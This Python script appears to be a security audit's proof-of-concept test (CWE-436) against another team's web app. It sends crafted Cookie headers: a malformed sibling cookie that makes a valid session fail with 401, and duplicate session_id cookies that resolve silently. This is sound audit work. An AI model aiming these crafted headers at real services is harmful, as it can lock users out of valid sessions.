#!/usr/bin/env python3
"""Test Case Eight (CWE-436): Malformed sibling cookies break valid sessions and duplicate session_id cookies resolve silently.

Run standalone or with pytest from a machine where this audit repo and Team ZAP's
repo are cloned in the same parent directory:
    python3 scripts/test_tc08_cookie_ambiguity.py
    pytest -v -s scripts/test_tc08_cookie_ambiguity.py
"""

from __future__ import annotations

import argparse
import contextlib
import http.client
import json
import os
import socket
import sys
import threading
import time
from pathlib import Path
from typing import Iterator, Tuple

DIVIDER = "=" * 78
REQUIRED_TARGET_FILES = ("app.py", "sessions.py", "resources.py")


def banner(tc_label: str, title: str, cwe: str, target_url: str) -> None:
    print(f"\n{DIVIDER}")
    print(f"[{tc_label}] {title}")
    print(f"CWE: {cwe} | Target: {target_url}")
    print(DIVIDER)


def step(num: int, text: str) -> None:
    print(f"  [Step {num}] {text}")


def detail(label: str, value: object) -> None:
    print(f"           -> {label}: {value}")


def confirmed(summary: str) -> None:
    print(f"  [CONFIRMED] {summary}")
    print(DIVIDER)


def find_target_repo(explicit_dir: str | None = None) -> Path:
    """Locate Team ZAP's repo when cloned alongside this audit repo."""

    def is_target_dir(path: Path) -> bool:
        return path.is_dir() and all((path / f).is_file() for f in REQUIRED_TARGET_FILES)

    env_dir = explicit_dir or os.getenv("MGP2_TARGET_DIR")
    if env_dir:
        candidate = Path(env_dir).expanduser().resolve()
        if is_target_dir(candidate):
            return candidate
        raise FileNotFoundError(
            f"Target directory {candidate} does not contain {', '.join(REQUIRED_TARGET_FILES)}"
        )

    script_dir = Path(__file__).resolve().parent
    search_roots = [Path.cwd().resolve(), script_dir, *list(script_dir.parents)[:3]]

    visited: set[Path] = set()
    for root in search_roots:
        if root in visited or not root.is_dir():
            continue
        visited.add(root)
        if is_target_dir(root):
            return root
        try:
            children = sorted(
                p for p in root.iterdir() if p.is_dir() and not p.name.startswith(".")
            )
        except PermissionError:
            continue
        for child in children:
            if is_target_dir(child):
                return child
            try:
                for grandchild in sorted(
                    p for p in child.iterdir() if p.is_dir() and not p.name.startswith(".")
                ):
                    if is_target_dir(grandchild):
                        return grandchild
            except PermissionError:
                continue

    raise FileNotFoundError(
        "Could not locate Team ZAP's repository (expected app.py, sessions.py, resources.py) "
        "in the current or sibling directory. Place both repositories in the same parent "
        "directory or pass --target-dir / set MGP2_TARGET_DIR."
    )


def load_target_repo(explicit_dir: str | None = None) -> Path:
    repo_dir = find_target_repo(explicit_dir)
    repo_str = str(repo_dir)
    if repo_str not in sys.path:
        sys.path.insert(0, repo_str)
    return repo_dir


@contextlib.contextmanager
def target_server(
    host: str | None = None,
    port: int | None = None,
    target_dir: str | None = None,
) -> Iterator[Tuple[str, int]]:
    """Use an external host/port if provided, else run an ephemeral local Team ZAP server."""
    ext_host = host or os.getenv("MGP2_HOST")
    ext_port_raw = str(port) if port is not None else os.getenv("MGP2_PORT")
    if ext_host:
        yield ext_host, int(ext_port_raw or "8000")
        return

    load_target_repo(target_dir)
    import app  # type: ignore

    application = app.Application()
    server = app.SessionHTTPServer(
        ("127.0.0.1", 0),
        app.make_handler(application),
        application,
    )
    bound_port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield "127.0.0.1", bound_port
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)


def http_request(
    host: str,
    port: int,
    method: str,
    path: str,
    body: bytes | str | None = None,
    headers: dict[str, str] | None = None,
) -> Tuple[int, dict[str, str], str]:
    conn = http.client.HTTPConnection(host, port, timeout=5)
    req_headers = dict(headers or {})
    raw_body = body.encode("utf-8") if isinstance(body, str) else body
    try:
        conn.request(method, path, body=raw_body, headers=req_headers)
        resp = conn.getresponse()
        resp_body = resp.read().decode("utf-8", errors="replace")
        resp_headers = {k.lower(): v for k, v in resp.getheaders()}
        return resp.status, resp_headers, resp_body
    finally:
        conn.close()


def extract_session_id(set_cookie_header: str) -> str:
    if "session_id=" not in set_cookie_header:
        raise RuntimeError(f"No session_id found in Set-Cookie header: {set_cookie_header!r}")
    return set_cookie_header.split("session_id=", 1)[1].split(";", 1)[0]


def login_token(host: str, port: int, username: str, password: str) -> Tuple[str, str]:
    payload = json.dumps({"username": username, "password": password})
    status, headers, body = http_request(
        host,
        port,
        "POST",
        "/login",
        body=payload,
        headers={"Content-Type": "application/json", "Accept": "application/json"},
    )
    assert status == 200, f"Login failed for {username}: HTTP {status} {body}"
    set_cookie = headers.get("set-cookie", "")
    return extract_session_id(set_cookie), set_cookie


def parse_cli_args(description: str) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description=description)
    parser.add_argument(
        "--host",
        default=None,
        help="Optional running server host (default: auto-start ephemeral local Team ZAP server)",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=None,
        help="Optional running server port when --host is specified (default: 8000)",
    )
    parser.add_argument(
        "--target-dir",
        default=None,
        help="Optional path to Team ZAP's repo (default: auto-discovered in sibling directory)",
    )
    return parser.parse_args()



def test_tc08_cookie_parsing_dos_and_duplicate_ambiguity(
    host: str | None = None,
    port: int | None = None,
    target_dir: str | None = None,
) -> None:
    with target_server(host, port, target_dir) as (srv_host, srv_port):
        base_url = f"http://{srv_host}:{srv_port}"
        banner(
            "Test Case Eight",
            "Malformed sibling cookies break valid sessions and duplicate session_id cookies resolve silently",
            "CWE-436",
            base_url,
        )

        step(1, "Sign in as user1 to obtain a valid session_id token")
        valid_token, _ = login_token(srv_host, srv_port, "user1", "user1")
        detail("Valid session_id", valid_token)

        step(2, "Send GET /session with a malformed sibling cookie before the valid session_id")
        malformed_cookie = f"broken[cookie=1; session_id={valid_token}"
        detail("Cookie Header Sent", malformed_cookie)
        status_dos, _, body_dos = http_request(
            srv_host,
            srv_port,
            "GET",
            "/session",
            headers={"Cookie": malformed_cookie, "Accept": "application/json"},
        )
        detail("Response", f"HTTP {status_dos} -> {body_dos}")
        assert status_dos == 401, f"Expected 401 Auth DoS, got {status_dos}"

        step(3, "Send GET /session with duplicate session_id cookies (valid first, bogus last)")
        dup_cookie = f"session_id={valid_token}; session_id=bogus_trailing_token"
        detail("Cookie Header Sent", dup_cookie)
        status_dup, _, body_dup = http_request(
            srv_host,
            srv_port,
            "GET",
            "/session",
            headers={"Cookie": dup_cookie, "Accept": "application/json"},
        )
        detail("Response", f"HTTP {status_dup} -> {body_dup}")
        assert status_dup == 401, f"Expected 401 when bogus token trails, got {status_dup}"

        step(4, "Send GET /session with reversed duplicate session_id cookies (bogus first, valid last)")
        rev_cookie = f"session_id=bogus_leading_token; session_id={valid_token}"
        detail("Cookie Header Sent", rev_cookie)
        status_rev, _, body_rev = http_request(
            srv_host,
            srv_port,
            "GET",
            "/session",
            headers={"Cookie": rev_cookie, "Accept": "application/json"},
        )
        detail("Response", f"HTTP {status_rev} -> {body_rev}")
        assert status_rev == 200, f"Expected 200 under last-wins behavior, got {status_rev}"

        confirmed(
            "Malformed sibling cookie caused CookieError (401 DoS), and duplicate session_id "
            "cookies silently resolved to the trailing value."
        )


def main() -> int:
    args = parse_cli_args("Test Case Eight: Cookie parsing DoS and duplicate session_id PoC")
    test_tc08_cookie_parsing_dos_and_duplicate_ambiguity(
        host=args.host, port=args.port, target_dir=args.target_dir
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
